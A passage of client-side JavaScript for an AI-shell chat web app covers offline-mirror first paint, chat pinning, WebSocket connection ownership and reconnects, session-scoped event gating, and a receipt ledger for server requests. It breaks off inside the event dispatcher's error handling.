const PENDING_VIEW_SLOW_MS = 6000;
let awaitingPaint = null; // name of the chat whose FIRST paint we are waiting for
let awaitingTimer = null;

function awaitPaint(name) {
  awaitingPaint = name;
  clearTimeout(awaitingTimer);
  renderLoadingTranscript();
  paintFromMirror(name);
  // A socket can report OPEN long after it died; the send then vanishes and no
  // event ever arrives to end the wait. Say so, and offer the one control that
  // fixes it, rather than spinning forever.
  awaitingTimer = setTimeout(() => {
    if (awaitingPaint === name) markPendingViewStalled();
  }, PENDING_VIEW_SLOW_MS);
}

// Any paint of the transcript ends the wait, whoever made it. Called from
// onReplay so no future painter has to remember to.
function paintLanded() {
  awaitingPaint = null;
  clearTimeout(awaitingTimer);
  awaitingTimer = null;
}

function renderLoadingTranscript() {
  // The outgoing chat's DOM is going away, so its live turn goes with it — the
  // same reasoning (and the same owner) as a replay that rebuilds.
  resetLiveTurn("rebuild");
  clearPendingSends();
  stopSpeaking();
  messagesEl.replaceChildren();
  clearQueueChips();
  const row = document.createElement("div");
  row.className = "msg notice loading-view";
  const spin = document.createElement("span");
  spin.className = "spin";
  const text = document.createElement("span");
  text.className = "loading-view-text";
  text.textContent = "Loading this chat…";
  row.append(spin, text);
  messagesEl.appendChild(row);
  scrollToEnd(true);
}

function markPendingViewStalled() {
  const row = messagesEl.querySelector(".loading-view");
  if (!row) return;
  row.querySelector(".spin")?.remove();
  row.querySelector(".loading-view-text").textContent =
    "Still loading — the connection may have stalled.";
  const retry = document.createElement("button");
  retry.type = "button";
  retry.className = "loading-view-retry";
  retry.textContent = "Reconnect";
  retry.onclick = () => { retry.remove(); reconnect(); };
  row.appendChild(retry);
}

// The mirror read is async, so the server can win the race while IndexedDB is
// still reading — and a cached copy must never overpaint an authoritative one.
// `awaitingPaint` IS that guard: onReplay clears it, so a paint that already
// happened silently cancels this one.
async function paintFromMirror(name) {
  const cached = await offlineLoad(name);
  if (!cached || awaitingPaint !== name) return;
  // Re-enter as `mirror` so the paint claims no fingerprint (#202): these events
  // came out of IndexedDB, capped and possibly in an older event shape, so the
  // replay that follows must rebuild over them rather than land "noop".
  enterSession(name, { source: "mirror", title: cached.meta.title || knownTitle(name) });
  onReplay({ events: cached.events, truncated: false });
}

// The chat we were waiting for cannot be painted at all. Leaving the spinner up
// would promise a transcript that is never coming.
function abandonPendingView(reason) {
  paintLanded();
  messagesEl.replaceChildren();
  addMsg("notice", reason);
}
// [PENDING-VIEW-END]

// The best title we already hold for a chat we are about to enter, so a warm
// paint doesn't flash the wrong name in the header. `undefined` leaves the
// header alone, which is what enterSession expects when nothing is known.
function knownTitle(name) {
  const known = recentSessions.find((s) => s.name === name);
  if (known && known.title) return known.title;
  const meta = offlineMeta.get(name);
  return (meta && meta.title) || undefined;
}

// First paint. Runs before connect() so the last chat is on screen while the
// socket is still opening — the same code path that made this cheap offline is
// what makes it fast online. A server hello/replay overwrites it moments later.
async function offlineFirstPaint() {
  try {
    // Nothing to pre-paint when a fresh chat was asked for ([OPEN-NEW]): the
    // last conversation would flash up and be replaced a moment later.
    if (openNewOnLoad) return;
    const urlSession = new URLSearchParams(location.search).get("session");
    const remembered = storeSession(urlSession) || localStorage.getItem("aish-session");
    let cached = remembered ? await offlineLoad(remembered) : null;
    if (!cached) {
      // The remembered chat can legitimately be missing from the mirror: an
      // EMPTY new chat is never mirrored (the server's own listing skips it),
      // and that is exactly what you leave behind by opening the app and not
      // typing. Landing on a blank screen with no chat to swipe from would
      // make the whole offline archive unreachable, so fall back to the newest
      // chat there IS.
      const metas = await offlineList();
      const newest = metas.sort((a, b) => (b.ts || 0) - (a.ts || 0))[0];
      if (newest) cached = await offlineLoad(newest.name);
    }
    // The socket won the race — the authoritative transcript is already up.
    if (!cached || serverPainted) return;
    // Short grace so a fast (LAN) replay wins OUTRIGHT: painting the mirror
    // first meant rendering the whole chat twice back to back, with the
    // authoritative paint queued behind the cached one — the app filled
    // SLOWER at home, where the mirror is least needed. On a slow link the
    // replay misses the window and the cached paint proceeds barely delayed,
    // which is the case the mirror exists for.
    await new Promise((resolve) => setTimeout(resolve, FIRST_PAINT_GRACE_MS));
    if (serverPainted) return;
    // The owner anchors the pager, the reconnect and the mirror's bookkeeping
    // to what is actually on screen — this path used to do only half of it.
    enterSession(cached.meta.name, { source: "boot", title: cached.meta.title || "aish" });
    onReplay({ events: cached.events, truncated: false });
    hideBootLoader(); // the mirror painted before the socket — drop the spinner now
  } catch { /* no mirror yet — the socket will fill the page in */ }
}

// ---- offline: pinning ("Available offline") -----------------------------
// [OFFLINE-PIN-STATE-START]
// ONE authority answers "is this chat pinned", for the label AND the tap.
// Two sources that can disagree was the "my pin got reset" bug: the menu
// label read the in-memory `offlineMeta` mirror — empty for a moment after
// every reload — while the toggle read IndexedDB, so a pinned chat's menu
// showed "Off" and tapping it to "pin" read the REAL state and flipped it,
// silently UNPINNING the chat the user was trying to protect. A label that
// can lie about a toggle's state is worse than a slow one.
//
// The authority is now the synced pin ledger ([PIN-SYNC]) — it loads
// synchronously at boot, so it has no empty-after-reload window at all. The
// IndexedDB meta is the FALLBACK, for a chat the ledger has never heard of
// (a pre-sync pin not yet seeded), and it is still a real store read, never
// the in-memory mirror. The `typeof` guard keeps this region extractable on
// its own (tests/js/test_offline_pin_state.js runs it in isolation).
async function offlineIsPinned(name) {
  if (!name) return false;
  if (typeof pinAt !== "undefined" && pinAt[name]) return Boolean(pinAt[name].p);
  const meta = await offlineSafe(idbGet("meta", name));
  return Boolean(meta && meta.pinned);
}
// [OFFLINE-PIN-STATE-END]

// The chat menu's Pin row, always from a real read. It shows "…" until the
// store answers, because a toggle that states the wrong value invites a tap
// that does the opposite of what you wanted — which is exactly how pinned chats
// were getting silently unpinned.
//
// It lives in the menu rather than the title bar: pinning is a per-chat setting
// you touch rarely, and the title row is the scarcest space in the app.
async function refreshOfflinePinUi() {
  const state = $("pin-state");
  if (!state) return;
  const name = currentSession;
  state.textContent = "…";
  let pinned;
  try {
    pinned = await offlineIsPinned(name);
  } catch {
    return; // stays "…": we genuinely don't know
  }
  if (name !== currentSession) return; // switched chats mid-read
  state.textContent = pinned ? "On" : "Off";
  $("menu-pin").classList.toggle("on", Boolean(pinned)); // the glyph is the signal
}

async function toggleOfflinePin() {
  if (!currentSession) { showToast("no chat to pin yet"); return; }
  const name = currentSession;
  // Flip from the same authority the label reads ([OFFLINE-PIN-STATE]) — the
  // tap must do what the label says it will.
  const pinned = !(await offlineIsPinned(name));
  if (pinned && !(await offlineSafe(idbGet("meta", name)))) {
    // Not mirrored yet (a brand-new chat, or a sync that hasn't reached it):
    // fetch it now so "available offline" is true the moment it is promised.
    // A failure doesn't block the pin — it still floats the chat and reaches
    // the other devices, and the ordinary sync mirrors it when it can.
    try {
      await offlineFetchSession(name, null);
    } catch { /* the next sync pass picks it up */ }
  }
  if (name !== currentSession) return; // switched chats mid-fetch
  setPin(name, pinned);
  showToast(pinned ? "pinned — kept at the top and offline, on every device" : "unpinned");
}

// There is deliberately no "clear offline copies" action. The mirror manages
// itself — capped, least-useful-first eviction, deleted chats dropped on the
// next sync — so clearing was a control for a problem that doesn't arise, and
// it also dropped the cached app shell, breaking "the app always opens offline"
// until the next successful load. Disposal and repair are both covered by
// deleting the installed app (or the browser's own clear-website-data).

// ---- websocket lifecycle -------------------------------------------------
let ws = null;
let backoff = 1000;
let reconnectTimer = null;
// A transient drop usually reconnects in well under a second, so we don't flash
// the red dot + "reconnecting" bar the instant the socket closes — we arm a
// short grace timer and only surface the warning if the outage outlives it. A
// successful onopen clears it, so a quick blip is never shown to the user (#129).
let connWarnTimer = null;
const CONN_WARN_DELAY = 2000;

// [RETIRE-START]
// The socket has ONE owner: the `ws` variable. connect() is reached from several
// places (initial load, the onclose backoff timer, reconnect(), a foregrounding
// phone) and each assigns a fresh socket to `ws` — but assigning the variable
// does NOT dispose the socket it replaced. An orphaned socket left OPEN keeps its
// onmessage handler alive and goes on delivering live events into handle(), so
// every user bubble and every timeline step renders once PER surviving socket
// (replay is immune — it replaceChildren()s — which is why only the live
// "working" state doubled). Neutralize the predecessor before it can double-feed:
// null its handlers so no stray onclose reschedules another connect, then close
// it. Idempotent and safe on a CONNECTING/CLOSING/CLOSED socket.
function retireSocket(sock) {
  if (!sock) return;
  sock.onmessage = null;
  sock.onopen = null;
  sock.onclose = null;
  sock.onerror = null;
  try { sock.close(); } catch { /* already closing/closed */ }
}
// [RETIRE-END]

// [SESSION-FIREWALL-START]
// Live deliveries are session-gated (#182). The bridge stamps every event it
// fans out with its session's name; an event naming a session other than the
// one on screen is dropped at the socket, BEFORE the dispatcher. This is the
// firewall the client-side switch window needs: a prefetched swipe (and an
// offline-mirror tap that later reconnects) moves `currentSession` before the
// server has processed the resume, and until the server moves this viewer
// between bridges the OLD session's live tail keeps arriving — its `done`
// used to render a bubble into the NEW chat's view. phase 3's answerAbandoned
// only covers one turn's leftovers; this gates every delivery.
//
// Unstamped events (client-direct messages: session_list, peek,
// errors, console_*) always pass — no `session` field means "not scoped".
// Cross-session BY DESIGN, and exempt:
//   hello           — the switch mechanism itself; it MOVES currentSession
//   session_changed — the roster plane (#204): a row about ANY chat, for every
//                     client whatever it is viewing. That this list kept
//                     growing one carve-out at a time is what said the roster
//                     needed its own channel rather than more exemptions
//   session_deleted — same, and dropping it strands a chat that is gone
//   session_restored — same again (#177): a chat coming back belongs to no
//                     conversation on screen, and dropping it leaves this
//                     device's Recently deleted list claiming it is still gone
//   session_state   — the roster plane's predecessor, kept for an old server
// session_renamed is exempt too: its handler is by-name and idempotent, and
// dropping it in the switch window would just desync a drawer/pager label.
// Replayed events never reach this gate (the replay loop feeds handle()
// directly) and carry no stamp anyway: the bridge stamps only the live
// delivery, keeping the recorded transcript byte-identical to a cold
// reconstruct_events replay.
const SESSION_CROSS_EVENTS = new Set([
  "hello", "session_changed", "session_deleted", "session_restored", "session_state",
  "session_renamed",
]);

function foreignSessionEvent(event, current) {
  if (!event.session || SESSION_CROSS_EVENTS.has(event.type)) return false;
  return event.session !== current;
}
// [SESSION-FIREWALL-END]

// [CONNECT-WIRE-START]
// The other half of the socket's ownership (see [RETIRE] above): this is the
// ONLY place that assigns `ws`. Fenced whole rather than just the wiring
// statements because a choreography test has to CALL it — the interleavings
// that produced #179 (a second connect over a live socket, a reconnect over a
// zombie, an out-of-order onclose) are only reachable by replacing a socket for
// real, not by re-reading the assignments. tests/js/test_choreo_socket_replace.js
// runs this function against a controllable fake WebSocket; test_ownership.js
// enforces that no third writer of `ws` appears outside this block.
function connect() {
  clearTimeout(reconnectTimer);
  // Exactly one live feed into handle(): drop whatever socket `ws` still points
  // at (a zombie, a slow CONNECTING attempt, a dead one an onclose hasn't
  // reported yet) before we overwrite the variable and lose the reference.
  retireSocket(ws);
  const proto = location.protocol === "https:" ? "wss:" : "ws:";
  const params = new URLSearchParams();
  if (token) params.set("token", token);
  // Name the session this device was on: after a server restart the active
  // session is a fresh empty chat, and without this every reconnect (and
  // every rev-mismatch reload) would silently move the user there.
  // A shared/deep link names the session (?session=<public id>); it wins on
  // load, else resume the last session this device was on. Map the public id
  // back to the store name for the server.
  const urlSession = new URLSearchParams(location.search).get("session");
  // `?new` ([OPEN-NEW]) names no session at all: we are about to ask for a
  // fresh one, and landing on the old chat first only to leave it reads as a
  // glitch.
  const lastSession = openNewOnLoad
    ? null
    : urlSession || localStorage.getItem("aish-session");
  if (lastSession) params.set("session", storeSession(lastSession));
  const query = params.size ? `?${params}` : "";
  ws = new WebSocket(`${proto}//${location.host}${BASE}ws${query}`);
  ws.onopen = () => {
    backoff = 1000;
    clearTimeout(connWarnTimer); // reconnected within the grace window — no warning
    connWarnTimer = null;
    $("connbar").hidden = true;
    connOk = true;
    updateDot();
    setOfflineMode(false);
    offlineSyncSoon(); // catch the mirror up on whatever happened while away
    checkAppVersion(); // server restarts are when the UI code changes
    if (openNewOnLoad) {
      // Cleared BEFORE the send, not after: this runs again on every
      // reconnect, and a flag still set there would open a chat each time the
      // phone woke up ([OPEN-NEW]).
      openNewOnLoad = false;
      act({ type: "new" }, { label: "the new chat" });
    }
  };
  ws.onmessage = (raw) => {
    const event = JSON.parse(raw.data);
    // Session firewall (#182, see [SESSION-FIREWALL]): a delivery for a chat
    // that is not on screen never reaches the dispatcher. Checked before the
    // dirty mark — a foreign event touches nothing in THIS view, and the
    // foreign session's own next replay accounts for it by fingerprint.
    if (foreignSessionEvent(event, currentSession)) return;
    // A live transcript-affecting event invalidates the rendered-view stash
    // (see [VIEWCACHE]). Marked HERE, not in handle(): the replay loop also
    // funnels through handle(), and replayed events are exactly what the
    // fingerprint already accounts for.
    if (!VIEW_SAFE_EVENTS.has(event.type)) viewDirty = true;
    handle(event);
  };
  ws.onclose = (event) => {
    // The socket that carried them is gone, so nothing will ever come back to
    // say whether they arrived. [PENDING-SEND] hands the text back to the
    // composer rather than leave a bubble claiming to be "Sending…" over a dead
    // connection. (A deliberate replacement nulls this handler in retireSocket,
    // so a reconnect we CHOSE never triggers it.)
    clearPendingSends();
    if (event.code === 4000) {
      connOk = false;
      updateDot();
      showToast("another device connected — this tab is detached");
      return; // deliberate replacement: do not fight over the session
    }
    if (event.code === 4403) {
      // In-app entry: iOS home-screen apps launch without query params and
      // have storage isolated from Safari, so the URL trick can't help there.
      connOk = false;
      updateDot();
      if (token) showToast("that token was rejected — check for typos");
      hideBootLoader(); // reveal the token form instead of a spinner over it
      $("token-gate").hidden = false;
      $("token-input").focus();
      return;
    }
    // Transient drop: defer the red dot + "reconnecting" bar past a grace window
    // so a sub-second blip stays invisible (#129). Arm once — don't reset it on
    // each failed retry, or a sustained outage would never surface.
    // …and once the offline bar has taken over, don't re-arm: every failed
    // retry would otherwise flash "reconnecting…" back on for an instant.
    if (connWarnTimer === null && $("connbar").hidden && !offlineMode) {
      connWarnTimer = setTimeout(() => {
        connWarnTimer = null;
        connOk = false;
        updateDot();
        $("connbar").hidden = false;
        // The socket has been down long enough to call it: switch the UI to
        // read-from-the-mirror mode. Retries continue underneath, and the first
        // successful onopen clears it.
        setOfflineMode(true);
      }, CONN_WARN_DELAY);
    }
    reconnectTimer = setTimeout(connect, backoff);
    backoff = Math.min(backoff * 2, 10000);
  };
}
// [CONNECT-WIRE-END]

// Manual nudge (#18): standalone PWA mode has no browser chrome to refresh
// from, so a stalled connection otherwise strands the user until they
// force-quit. A socket can also look OPEN to the browser long after the
// underlying connection actually died (e.g. the phone slept through a
// network change) — drop whatever we have unconditionally and retry now
// instead of waiting out the backoff ladder.
function reconnect() {
  clearTimeout(reconnectTimer);
  backoff = 1000;
  connOk = false;
  updateDot();
  // connect() now retires the previous socket itself (see retireSocket), so the
  // old hand-rolled teardown here is redundant — but keep the deliberate reset
  // of backoff/dot above; the socket disposal belongs to connect().
  connect();
}

// New chat over a socket that already knows it's dead (CLOSING/CLOSED/
// CONNECTING) would otherwise just toast "not connected" and go nowhere —
// reconnect first and ask for the fresh chat once the new socket is up. A
// "zombie" socket (readyState still OPEN, dead underneath) isn't detectable
// here; the manual Reconnect control covers that case (#18).
function requestNewChat() {
  if (!ws || ws.readyState !== WebSocket.OPEN) {
    reconnect();
    ws.addEventListener("open", () => act({ type: "new" }, { label: "the new chat" }), { once: true });
    return;
  }
  act({ type: "new" }, { label: "the new chat" });
}

let appVersion = null;

async function checkAppVersion() {
  // A long-lived tab/PWA keeps running old JS across server upgrades and
  // silently speaks an outdated protocol. Compare the served app.js
  // fingerprint on every (re)connect; reload when it changed — the replay
  // mechanism restores the full view afterwards.
  try {
    const response = await fetch("app.js", { method: "HEAD", cache: "no-store" });
    const tag = response.headers.get("etag") || response.headers.get("last-modified");
    if (!tag) return;
    if (appVersion === null) {
      appVersion = tag;
    } else if (tag !== appVersion) {
      showToast("aish-web updated — reloading");
      setTimeout(() => reloadThrottled("asset"), 1000);
    }
  } catch { /* offline blip; next reconnect checks again */ }
}

function send(message) {
  if (!ws || ws.readyState !== WebSocket.OPEN) {
    // Offline is read-only by design (see the offline mirror notes above), so
    // say which it is: a blip worth retrying, or a state the user should stop
    // fighting. Composer drafts are already preserved either way.
    showToast(offlineMode ? "offline — you can read past chats, not send" : "not connected");
    return false;
  }
  ws.send(JSON.stringify(message));
  return true;
}

// [ACK-LEDGER-START]
// HANDING A REQUEST TO THE SOCKET IS NOT THE SAME AS IT HAPPENING, and in a
// PWA that is not pedantry: the socket can report OPEN long after it died,
// accepting everything and answering nothing, which is what a phone has after
// a sleep. `send()` returning true means "the browser took the bytes" and
// nothing more.
//
// The client used to treat it as "done" everywhere, and the UI said so — the
// approval card greyed out, the queue chip vanished, the header said
// "Stopping…", the title changed. Every one of those was a claim about the
// SERVER made on the strength of a local function call, and when the socket
// was a zombie every one of them was false: the gate stayed parked holding a
// command, the message you cancelled ran anyway, the task went on. A delete
// was how it surfaced (#210) — the log file was still there hours later.
//
// So: an ACT is a request that changes something over there, and it is
// outstanding until the server RECEIPTS it. The receipt is generic — the
// server stamps one for any message carrying a `rid`, at the dispatch point
// rather than in each handler, so no request type can be forgotten and a new
// one is covered before anyone thinks about it. It says "handled", never
// "succeeded"; what happened is carried by the events each feature already
// emits, and those still drive the UI.
//
// What an act owes the user when it goes unreceipted is a `lost` callback:
// UNDO WHATEVER THE UI CLAIMED. A claim that cannot be undone must not be
// made in the first place — that is the whole discipline, and it is why the
// call sites below hand over their own repair rather than this block guessing.
//
// Deliberately NOT here: retrying. The request may well have arrived and had
// its receipt die on the way back, so "unreceipted" means UNCONFIRMED, not
// "did not happen" — the wording says so, and every act is one the user can
// simply do again. Automatically re-issuing an approval, a stop or a delete
// on a guess is a worse failure than the one being fixed.
//
// Reads (`sessions`, `files`, `models`, `jobs`, `peek`) are deliberately not
// acts: a lost query paints nothing and asking again is free, so receipting
// them would buy a toast nobody needs.
const ACK_MS = 8000;         // how long a receipt may take before we speak up
const ACK_SWEEP_MS = 1000;   // granularity of the check — one timer, not N
let ackSeq = 0;
const outstanding = new Map(); // rid -> { label, due, lost }
let ackTimer = null;

// Send a state-changing request and hold it open until the server receipts it.
// `label` names the ACTION in the user's words ("the approval", "cancelling
// that message") — it is what they read if it goes missing. `lost` undoes
// whatever the UI claimed; omit it only when the UI claimed nothing.
function act(message, { label, lost } = {}) {
  const rid = `r${++ackSeq}`;
  if (!send({ ...message, rid })) {
    // Never even handed over. Say which action failed, not just that the
    // socket is down — the user asked for a THING, and `send`'s own notice
    // names the connection instead.
    if (label) showToast(`${label} didn't happen — ${offlineMode ? "you are offline" : "not connected"}`);
    if (lost) lost();
    return false;
  }
  outstanding.set(rid, { label, due: Date.now() + ACK_MS, lost });
  armAckSweep();
  return true;
}

function onAck(rid) {
  outstanding.delete(rid);
  if (!outstanding.size) { clearTimeout(ackTimer); ackTimer = null; }
}

function armAckSweep() {
  if (ackTimer) return;
  ackTimer = setTimeout(sweepAcks, ACK_SWEEP_MS);
}

// One sweep for all of them: a dead socket strands everything at once, and N
// toasts stomping each other in a single toast slot would tell the user less
// than one honest sentence.
function sweepAcks() {
  ackTimer = null;
  const now = Date.now();
  const lost = [];
  for (const [rid, item] of outstanding) {
    if (item.due > now) continue;
    outstanding.delete(rid);
    lost.push(item);
  }
  if (lost.length) {
    for (const item of lost) { if (item.lost) item.lost(); }
    const labels = lost.map((i) => i.label).filter(Boolean);
    const what = labels.length === 1 ? labels[0]
      : labels.length ? `${labels.length} actions` : "that";
    // "may not have" is the truth: the request could have arrived and had its
    // receipt die on the way back. Overstating it would teach the user to
    // distrust a message that is usually right.
    showToast(`${what} may not have reached aish — reconnecting`);
    reconnect(); // whatever it was, this socket is not carrying traffic
  }
  if (outstanding.size) armAckSweep();
}
// [ACK-LEDGER-END]

// [WAKE-START]
// Waking the app is the single most defect-dense moment in the client: the
// phone has been asleep, so deferred work never ran, and the socket may be dead
// without ever having said so. Two subsystems are reconciled here — the offline
// mirror and the connection — which is why this is a NAMED function registered
// rather than an anonymous listener: tests/js/test_choreo_wake.js drives it
// directly, and a listener you cannot call is a listener you cannot test.
// (The two other visibilitychange listeners in this file are unrelated — the
// viewport snap and the read-aloud wake lock — and are deliberately left alone;
// this is fencing, not refactoring for its own sake.)
function onPageWake() {
  if (document.hidden) {
    // Putting the app away is the moment the mirror matters: the sync loop
    // skips the on-screen chat while visible (it re-syncs every turn and the
    // user is looking at the live copy), so catch it up now — locking the
    // phone right after an answer still leaves that answer readable offline.
    // Called directly, not via offlineSyncSoon: a hidden page's timers may
    // never fire.
    offlineSyncOnce();
    return;
  }
  // Phone unlock: reconnect immediately instead of waiting out the backoff.
  if (!ws || ws.readyState === WebSocket.CLOSED) connect();
}
document.addEventListener("visibilitychange", onPageWake);
// [WAKE-END]

// ---- event dispatch ------------------------------------------------------
let answerEl = null; // the assistant block tokens append to
let answerText = "";
let sawAnswer = false; // any tokens streamed since the task started —
// echo lines close the answer block, so this (not answerText) decides
// whether done.result still needs rendering
// Streaming renders incrementally: blocks above the last committed blank
// line are stable DOM that is never rebuilt (so an embedded image decodes
// once, not once per token), and renders are coalesced to one per frame.
let answerStableLen = 0; // chars of answerText already in stable DOM
let answerStableNodes = 0; // answerEl children that are stable
let answerCardIds = new Set(); // videos carded in the stable prefix ([ONE-CARD])
let answerRenderQueued = false;
// This turn's answer was thrown away mid-stream by a replay (see resetLiveTurn):
// stale LIVE tokens for it are dropped, replayed ones re-open it. Rides with
// sawAnswer's turn boundaries — set only by the owner below, cleared by
// authoritative replayed content, by `done`, and by a LIVE `user` event (a
// replayed one is the rebuild of the abandoned turn itself, not a new one).
let answerAbandoned = false;
const cards = new Map(); // approval id -> card element

// [TURN-RESET-START]
// The live turn's render state — the bubble tokens stream into, its stable-prefix
// bookkeeping, the pending approval cards, and the open activity trace — is ONE
// cluster, so it gets ONE reset. It used to be zeroed by hand inside onReplay,
// which is reachable MID-STREAM from three paths that never asked whether a turn
// was running (the socket's own `replay`, an offline mirror tap, and the prefetch
// paint of a committed swipe), and that hand-rolled subset left two things out:
// the open trace was never closed, so a live one survived into the NEXT chat and
// collected its steps, and the half-streamed bubble was dropped while its tail
// kept arriving.
//
// `landing` is replayLanding's verdict, and the first thing this owns is that a
// "noop" landing resets NOTHING. "noop" means the DOM already IS this transcript
// — the reconnect re-replay after every phone unlock lands there, while a turn
// may genuinely still be running, and tearing that turn down would be the very
// bug this function exists to fix. Only a landing that REPLACES the transcript
// (reuse/rebuild) ends the live turn along with it.
function resetLiveTurn(landing) {
  if (landing === "noop") return;
  // A turn was streaming when this replay landed. The bubble goes with the DOM
  // that is about to be replaced, and the tail of the stream would paint a
  // TRUNCATED answer into a fresh one — and, by setting sawAnswer, suppress the
  // `done` render that carries the whole text. So abandon the answer: onToken
  // drops the stale LIVE tail, while REPLAYED tokens (this same replay usually
  // carries the partial answer — the server's transcript records them) are
  // authoritative and re-open the turn, rebuilding the bubble the live tail then
  // continues into. Worst case — a replay with no token for this turn — the
  // failure mode is "no live streaming until `done`", never a duplicated or
  // half-written answer.
  if (answerEl) answerAbandoned = true;
  answerEl = null;
  answerText = "";
  answerStableLen = 0;
  answerStableNodes = 0;
  answerCardIds = new Set();
  sawAnswer = false;
  cards.clear();
  pendingCards = 0;
  syncPendingApproval(); // the sticky card's yield goes with the cards it yielded to
  renderedAnswers = 0; // fork ordinals restart with the rebuilt transcript
  finishTrace(); // the open trace belongs to the turn whose DOM just went away
  // The clock goes with the turn. The replay about to run re-derives it from the
  // transcript it paints, so leaving the old value would let one chat's origin
  // date another chat's card — the case where the replayed transcript is trimmed
  // past its own opening user event and sets nothing at all.
  turnStart = 0;
}
// [TURN-RESET-END]

function handle(event) {
  switch (event.type) {
    case "hello": onHello(event); break;
    case "replay":
      serverPainted = true;
      onReplay(event);
      settleFreshShares(); // a `chat=new` share parked by the hello now has its answer (#393)
      break;
    case "user":
      closeAnswer();
      finishTrace(); // close any trace from a prior turn before the new one
      removeQueueChip(event.text); // a queued message that just started running
      // The server's own version of this turn supersedes the bubble we drew on
      // send ([PENDING-SEND]) — it carries the stamp, the turn id and any
      // attachment notes, so it replaces rather than merely confirms.
      if (!replaying) resolvePendingSend(event.text);
      retireQuickReplies();
      // The rerun button belongs to the last ANSWER: attachAnswerTools retires
      // it when the next answer lands. Don't retire it here on the user turn —
      // user-only turns (/cd, a bare !command) produce no answer and would
      // otherwise strip the last answer's rerun for good (survives replay too).

      sawAnswer = false;
      // A LIVE user turn always streams afresh. A REPLAYED one is a
      // reconstruction, not a new turn — and it is exactly what the replay that
      // just abandoned a half-streamed answer rebuilds, so clearing the flag
      // here would hand the still-arriving tail a bubble of its own (#181).
      if (!replaying) answerAbandoned = false;
      userCmdBlock = null; // a new turn supersedes any dangling ! command block
      taskErrored = false; // a new turn clears the prior error's red dot
      // The turn's origin, for the answer's timing readout and the live trace
      // card's clock. A live turn starts now; a replayed one carries its real
      // start from the server (replayedTurnStart).
      turnStart = replaying ? replayedTurnStart(event) : Date.now();
      // Busy is the SERVER's word — `hello` carries it, live events move it. A
      // replayed transcript must not re-derive it: the window can be trimmed
      // past the running turn's `user` event, and a replayed `done` that
      // cleared busy left a running chat with an idle dot and (#398) no card
      // to stop it from — the landing builds that card from `clientBusy`.
      if (!replaying) setBusy(true);
      // A synthetic turn is aish's own text (a resume note, an automation's
      // trigger prompt), so it must not seed the chat title or the composer's
      // prompt history — both are records of what YOU asked (#171).
      // Stripped first: a photo sent with no words would otherwise title the
      // chat with the note aish wrote to itself, path and all.
      if (!sessionTitled && event.synthetic !== "resume") {
        setTitle((stripAttachmentNotes(event.text) || event.text).split("\n")[0]);
      }
      if (!event.synthetic) rememberPrompt(stripAttachmentNotes(event.text));
      lastUserPrompt = stripAttachmentNotes(event.text); // for error Retry
      // A user-direct `!` command is already fully shown by the terminal block
      // that follows — its prompt line carries the command. The extra blue
      // user-input bubble duplicated that and, on a restored session, rendered
      // the raw (multi-line) command as if typed into chat (#154). So skip the
      // bubble for `!` commands; the turn-boundary handling above still runs.
      // A synthetic turn takes the system-note row for the same reason: only
      // the rendering differs, every turn side effect above still fires.
      //
      // Which turn the card below is stamped with (#243). addUserMsg stamps a
      // typed prompt's id; a ! command and a synthetic turn draw no user
      // bubble, so it is stamped here or the card inherits the PREVIOUS turn's.
      // A ! command's is deliberately empty: its `done` names no record (the
      // replay drops the id too, session.py), and an id would keep an
      // "Answered" card under a terminal block that hot and cold disagree on.
      currentTurnId = event.text.startsWith("!") ? "" : (event.turn || "");
      turnAnchorEl = event.text.startsWith("!")
        ? null
        : event.synthetic
          ? addSystemMsg(event.synthetic, event.text)
          : addUserMsg(event.text, event.at, event.turn, event.files);
      // The turn's card exists from the moment the turn does (#398): in its
      // "Working…" head state, with Stop, so the first step lands INSIDE it
      // rather than replacing a bottom status line that was only ever a
      // placeholder for this gap. Built AFTER the bubble it follows, and by
      // the one creator — a step for a turn whose start fell outside the
      // replay window still builds it lazily ([TRACE-OPEN]).
      ensureTrace();
      // Your own message always comes into view, even if you were scrolled up.
      if (!replaying) scrollToEnd(true);
      break;
    case "queued":
      // The agent was busy, so this message waits its turn as a chip instead of
      // a transcript bubble — the other way a send is accounted for.
      resolvePendingSend(event.text);
      addQueueChip(event.text);
      break;
    case "dequeued": removeQueueChip(event.text); break;
    // The share inbox is server-owned and not per-chat: every repaint is the
    // full list, so a claim on the phone clears the chip on the laptop too.
    case "shared": renderShares(event.items || []); break;
    case "cwd_queued": addCwdChip(event.path); break;
    case "objective": onObjective(event); break;
    case "cwd_dequeued": removeCwdChip(); break;
    case "token": onToken(event.text); break;
    case "delivery": onDelivery(event); break;
    case "echo":
      // The activity trace already shows a run_command's approval + result and
      // its own Stop/Stopping state, so drop the approver's redundant
      // confirmation and the "stop requested" line while a trace is open.
      // `session-allowed` is the wording every log written before the chat
      // rename carries, and a replay must render as the live turn did (L2), so
      // both spellings are recognised — the server only ever emits the new one.
      if (currentTrace && /^[✓✕] (auto-approved|session-allowed|chat-allowed|always-allowed|blocked|stop requested)/.test(event.text)) break;
      closeAnswer();
      addAnsiMsg("echo", event.text);
      break;
    case "stream": traceStream(event.text); break;
    case "command_start": onCommandStart(event); break;
    case "command_end": onCommandEnd(event); break;
    case "step": event.after_turn ? afterTurnStep(event) : traceStep(event); break;
    case "workspace": addWorkspaceNote(event.change, event.path); break;
    case "compact_link": addCompactLink(event); break;
    case "redacted": addRedactedMsg(); break;
    case "rating": markRating(event.turn, event.rating, event.comment); break;
    case "ack": onAck(event.rid); break;
    case "error":
      // [ERROR-KIND-START]
      // An `error` says one of two unrelated things, and everything below the
      // guards is written for exactly one of them: YOUR TURN FAILED. That ends
      // the turn — close the answer, close the live trace, clear busy, offer
      // Retry, push a notification.
      //
      // The other kind is a REFUSAL of the request you just made, and it says
      // nothing whatsoever about the turn. Running them through the same path
      // is what made refusing to delete a message while the chat was working
      // tear down the RUNNING turn's card — taking Stop and Retry with it, and
      // stranding a task with no way to reach it. The refusal was right; it
      // just also destroyed the thing it was protecting.
      //
      // Told apart by the machine-readable code, never the prose: the server
      // stamps `refused` at the site that knows (WebServer._refuse), because a
      // turn failure goes through the bridge and a refusal goes down one
      // socket — a distinction the far end cannot re-derive. A refusal is a
      // toast: transient feedback about an action, like every other refused
      // action in this app.
      if (event.code === "no_such_session") { onSessionGone(event.name || ""); break; }
      if (event.code) {
        // A refusal ends whatever it refused; the backfill control must not be
        // left saying "loading" when the server has already said no ([BACKFILL]).
        backfillFromBottom = -1;
        endBackfill();
        showToast(event.text);
        break;
      }
      // [ERROR-KIND-END]
      closeAnswer();
      finishTrace(true); // #48: a mid-turn error must close the live trace, not leave it stuck "Working…"
      turnStart = 0;
      addErrorMsg(event.text);
      // A live error means the current task failed → red dot. A REPLAYED error
      // (a past interrupted turn on a freshly-loaded session) must not: the
